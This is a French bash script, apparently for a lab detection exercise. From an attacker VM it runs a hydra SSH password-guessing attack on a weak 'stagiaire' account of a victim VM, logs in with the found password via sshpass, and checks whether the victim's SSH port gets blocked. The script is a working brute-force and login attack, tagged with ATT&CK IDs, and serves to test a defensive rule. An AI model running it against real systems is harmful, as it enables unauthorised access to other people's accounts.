#!/usr/bin/env bash
# Scénario 1, à lancer dans la VM attaquant. Cible : le compte faible « stagiaire » de la VM victime.
#   echec  : quatorze mots de passe faux, l'attaque échoue
#   succes : les mêmes, puis le bon, et une connexion avec ce mot de passe
set -euo pipefail
MODE=${1:-succes}; CIBLE=${2:-victime}
LISTE=$(mktemp); trap 'rm -f "$LISTE"' EXIT
printf '%s\n' 123456 password motdepasse qwerty admin stagiaire 2026 bonjour soleil letmein azerty root tunis 000000 > "$LISTE"
OPT=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 -o LogLevel=ERROR -o ServerAliveInterval=4 -o ServerAliveCountMax=2)
case $MODE in
  echec) ;;
  succes) echo azerty123 >> "$LISTE" ;;
  *) echo "Usage : $0 echec|succes [cible]"; exit 1 ;;
esac

date '+%F %T %z  début, T1110.001 Password Guessing'
# Le bon mot de passe est en dernier : il vient après assez d'échecs pour déclencher la règle 5763.
hydra -I -t 4 -l stagiaire -P "$LISTE" "ssh://$CIBLE" | grep -vE '^(Hydra|\[WARNING\])' || true

if [ "$MODE" = succes ]; then
  date '+%F %T %z  connexion avec le mot de passe trouvé, T1078.003 et T1021.004'
  timeout 20 sshpass -p azerty123 ssh "${OPT[@]}" "stagiaire@$CIBLE" 'id; hostname' || echo "connexion refusée ou bloquée"
fi

echo "Attente du blocage"
for _ in $(seq 1 15); do
  if ! timeout 4 bash -c "exec 3<>/dev/tcp/$CIBLE/22" 2>/dev/null; then
    date '+%F %T %z  le port SSH de la victime ne répond plus : blocage constaté'
    exit 0
  fi
  sleep 3
done
date '+%F %T %z  le port SSH répond toujours : aucun blocage'
exit 1
